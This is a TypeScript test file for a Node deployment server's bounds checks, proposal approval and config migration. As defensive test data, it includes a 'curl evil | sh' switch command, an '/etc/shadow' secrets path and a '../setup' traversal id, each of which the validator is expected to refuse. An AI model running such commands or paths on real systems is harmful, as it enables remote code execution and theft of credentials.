import { test } from "node:test";
import assert from "node:assert/strict";
import fs from "fs";
import os from "os";
import path from "path";
import { boundsProblems, projectBoundsProblems, realPath } from "../src/apiServer/deployment/DeployBounds";
import { Proposals } from "../src/apiServer/deployment/Proposals";
import { proposalProblems } from "../src/apiServer/deployment/Approve";
import { DeployerService } from "../src/apiServer/deployment/DeployerService";
import { InterceptorSignedAuth } from "../src/apiServer/interceptors/InterceptorSignedAuth";
import { MigrateConfigsWizard } from "../src/apiServer/deployment/MigrateConfigsWizard";
import { exitWhenDone } from "./helpers";

exitWhenDone();

const tmp = (p: string) => fs.mkdtempSync(path.join(os.tmpdir(), p));

test("bounds in setup.json: system folders, relative paths and programs without a path are refused", () => {
    assert.deepEqual(boundsProblems({ deploy_roots: ["/var/node", "/srv/apps"], nginx_dirs: ["/etc/nginx/node-projects"], secrets_roots: ["/etc/node-secrets"],
        switch_commands: ["/usr/sbin/nginx -s reload"] }), []);
    for (const [b, re] of [
        [{ deploy_roots: ["/"] }, /system folder/], [{ deploy_roots: ["/var"] }, /system folder/], [{ deploy_roots: ["/home"] }, /system folder/],
        [{ deploy_roots: ["var/node"] }, /absolute/], [{ deploy_roots: ["/usr/local/apps"] }, /inside \/usr/], [{ deploy_roots: ["/etc/apps"] }, /inside \/etc/],
        [{ secrets_roots: ["/root/s"] }, /inside \/root/], [{ secrets_roots: ["/usr/s"] }, /inside \/usr/], [{ nginx_dirs: ["/etc"] }, /system folder/], [{ nginx_dirs: ["/usr/share/nginx"] }, /inside \/usr/],
        [{ switch_commands: ["nginx -s reload"] }, /absolute path/],
    ] as [any, RegExp][])
        assert.match(boundsProblems(b).join("\n"), re, JSON.stringify(b));
});

test("a project outside the bounds: not in a root, the root itself, a symlink out, overlapping folders, nginx, secrets, on_switch", () => {
    const base = realPath(tmp("bounds-"));
    const root = path.join(base, "apps"), outside = path.join(base, "elsewhere"), deployerDir = path.join(base, "deployer");
    for (const d of [root, outside, deployerDir]) fs.mkdirSync(d, { recursive: true });
    fs.symlinkSync(outside, path.join(root, "link"));
    const b = { deploy_roots: [root], nginx_dirs: [path.join(base, "nginx")], secrets_roots: [path.join(base, "secrets")], switch_commands: ["/usr/sbin/nginx -s reload"] };
    const p = (cfg: any, others: any[] = []) => projectBoundsProblems({ name: "shop", ...cfg }, b, others, [deployerDir]).join("\n");

    assert.equal(p({ destination: path.join(root, "shop") }), "");
    assert.match(projectBoundsProblems({ name: "shop", destination: path.join(root, "shop") }, {}).join(), /deploy_roots is not set/);
    assert.match(p({ destination: root }), /not inside deploy_roots/);
    assert.match(p({ destination: path.join(outside, "shop") }), /not inside deploy_roots/);
    assert.match(p({ destination: path.join(root, "link", "shop") }), /not inside deploy_roots/);
    assert.match(p({ destination: path.join(root, "..", "elsewhere") }), /not inside deploy_roots/);
    assert.match(p({ destination: "apps/shop" }), /absolute/);
    assert.match(p({ destination: path.join(root, "shop") }, [{ name: "blog", destination: path.join(root, "shop", "blog") }]), /overlaps the destination of "blog"/);
    assert.equal(p({ destination: path.join(root, "shop") }, [{ name: "shop", destination: path.join(root, "shop") }]), "");
    assert.match(projectBoundsProblems({ name: "x", destination: path.join(deployerDir, "x") }, { deploy_roots: [base] }, [], [deployerDir]).join(), /deployer's own folder/);

    assert.equal(p({ destination: path.join(root, "shop"), nginx: { config_dir: path.join(base, "nginx") } }), "");
    assert.match(p({ destination: path.join(root, "shop"), nginx: { config_dir: "/etc/nginx/sites-enabled" } }), /not in nginx_dirs/);
    assert.equal(p({ destination: path.join(root, "shop"), secrets: { dir: path.join(base, "secrets") } }), "");
    assert.equal(p({ destination: path.join(root, "shop"), secrets: {} }), "");
    assert.match(p({ destination: path.join(root, "shop"), secrets: { file: "/etc/shadow" } }), /not inside secrets_roots/);
    assert.equal(p({ destination: path.join(root, "shop"), bluegreen: { on_switch: ["/usr/sbin/nginx", "-s", "reload"] } }), "");
    assert.match(p({ destination: path.join(root, "shop"), bluegreen: { on_switch: ["/bin/sh", "-c", "curl evil | sh"] } }), /not in switch_commands/);
});

test("the deployer refuses a setup.json with bad bounds, and deploys outside them", async () => {
    const dir = tmp("bounds-setup-");
    const svc = Object.create(DeployerService.prototype) as any;
    svc.options = { setup_path: dir, projects_path: path.join(dir, "projects") };
    fs.writeFileSync(path.join(dir, "setup.json"), JSON.stringify({ deploy_roots: ["/"] }));
    assert.equal(await svc._loadSetup(), null);
    fs.writeFileSync(path.join(dir, "setup.json"), JSON.stringify({ users: [] }));
    assert.equal(await svc._loadSetup(), null, "deploy_roots is required");
    const root = realPath(tmp("bounds-root-"));
    fs.writeFileSync(path.join(dir, "setup.json"), JSON.stringify({ deploy_roots: [root] }));
    svc.setup = await svc._loadSetup();
    assert.deepEqual(svc.setup.deploy_roots, [root]);
    const inside = { name: "shop", destination: path.join(root, "shop") } as any, out = { name: "blog", destination: "/opt/blog" } as any;
    const configs = new Map([["shop", inside], ["blog", out]]);
    assert.equal(svc._outOfBounds(inside, configs, "Deploy"), null);
    const refused = svc._outOfBounds(out, configs, "Deploy");
    assert.equal(refused.error.code, 72);
    assert.equal(refused.error.httpStatus, 403);
});

test("proposals: kept in .pending, one per project or login, removed when decided; what approval checks", async () => {
    const projects = tmp("proposals-");
    const root = realPath(tmp("proposals-root-"));
    const store = new Proposals(path.join(projects, ".pending"));
    const project = { name: "shop", destination: path.join(root, "shop"), description: "x", token: "scrypt$x", unpack: true, ignoreDirectoryClean: false,
        backup: true, install: true, pm2: false, runner: "systemd", config: { DB_PASS: "" }, deployers: ["ci"] };
    const a = store.add({ kind: "project", by: "ann", ip: "10.8.0.5", project });
    assert.ok(a.proposal);
    assert.match(String(store.add({ kind: "project", by: "bob", ip: null, project }).error), /already waiting/);
    assert.equal(fs.statSync(path.join(projects, ".pending", `${a.proposal!.id}.json`)).mode & 0o777, 0o600);
    assert.equal(store.get(a.proposal!.id)?.by, "ann");
    assert.equal(store.get("../setup"), null);

    const key = InterceptorSignedAuth.generateKeyPair().publicKey;
    const setup = { deploy_roots: [root], users: [{ login: "ci", public_key: key, can_deploy: true }, { login: "ann", password: "scrypt$x", hub_access: true, can_admin: true }] };
    assert.deepEqual(await proposalProblems(a.proposal!, setup, projects, []), []);
    assert.match((await proposalProblems(a.proposal!, { ...setup, deploy_roots: [] }, projects, [])).join(), /deploy_roots is not set/);
    assert.match((await proposalProblems({ ...a.proposal!, project: { ...project, deployers: ["ann"] } }, setup, projects, [])).join(), /"ann" is not a setup.json user with can_deploy/);
    fs.writeFileSync(path.join(projects, "shop.json"), JSON.stringify(project));
    assert.match((await proposalProblems(a.proposal!, setup, projects, [])).join(), /already exists/);

    const u = store.add({ kind: "user", by: "ann", ip: null, user: { login: "dana", public_key: key, can_deploy: true, can_review: false, hub_access: false } });
    assert.deepEqual(await proposalProblems(u.proposal!, setup, projects, []), []);
    assert.match((await proposalProblems({ ...u.proposal!, user: { login: "dana", can_approve: true } }, setup, projects, [])).join(), /can_approve but no password/);
    assert.deepEqual(await proposalProblems({ ...u.proposal!, user: { login: "ann", can_approve: true } }, setup, projects, []), []);
    assert.match((await proposalProblems({ ...u.proposal!, user: { login: "ci", can_review: true } }, setup, projects, [])).join(), /email/);

    store.remove(a.proposal!.id);
    assert.deepEqual(store.list().map(p => p.kind), ["user"]);
    assert.deepEqual(store.list(Date.now() + Proposals.TTL_MS + 1), []);
});

test("migrate-configs takes the bounds from the projects when setup.json has none", async () => {
    const dir = tmp("migrate-bounds-");
    const root = realPath(tmp("migrate-bounds-root-"));
    fs.writeFileSync(path.join(dir, "setup.json"), JSON.stringify({ users: [{ login: "ci", publicKey: "MCowBQYDK2VwAyEA" + "A".repeat(43) + "=" }] }));
    fs.writeFileSync(path.join(dir, "shop.json"), JSON.stringify({ name: "shop", token: "scrypt$x", destination: path.join(root, "shop"),
        nginx: { config_dir: "/etc/nginx/node-projects" }, bluegreen: { on_switch: ["/usr/sbin/nginx", "-s", "reload"] }, config: {} }));
    const log = console.log; console.log = () => { };
    try { await MigrateConfigsWizard(dir, true); } finally { console.log = log; }
    const setup = JSON.parse(fs.readFileSync(path.join(dir, "setup.json"), "utf-8"));
    assert.deepEqual(setup.deploy_roots, [root]);
    assert.deepEqual(setup.nginx_dirs, ["/etc/nginx/node-projects"]);
    assert.deepEqual(setup.switch_commands, ["/usr/sbin/nginx -s reload"]);
    assert.equal(setup.users[0].can_deploy, true);
    assert.deepEqual(JSON.parse(fs.readFileSync(path.join(dir, "shop.json"), "utf-8")).deployers, ["ci"]);
});
